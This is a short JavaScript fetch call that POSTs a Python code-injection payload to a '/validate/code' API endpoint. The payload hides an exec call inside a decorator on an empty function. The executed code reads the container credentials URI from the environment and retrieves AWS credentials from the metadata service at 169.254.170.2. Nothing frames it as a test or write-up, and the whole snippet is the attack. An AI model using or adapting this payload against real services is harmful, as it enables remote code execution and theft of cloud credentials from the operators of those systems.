fetch(baseUrl + "/api/v1/validate/code", {
  method: "POST",
  body: JSON.stringify({code: "@exec('import os,urllib.request; u=os.environ.get(\"AWS_CONTAINER_CREDENTIALS_RELATIVE_URI\"); print(urllib.request.urlopen(\"http://169.254.170.2\"+u).read())', {})\ndef f(): pass"})
});
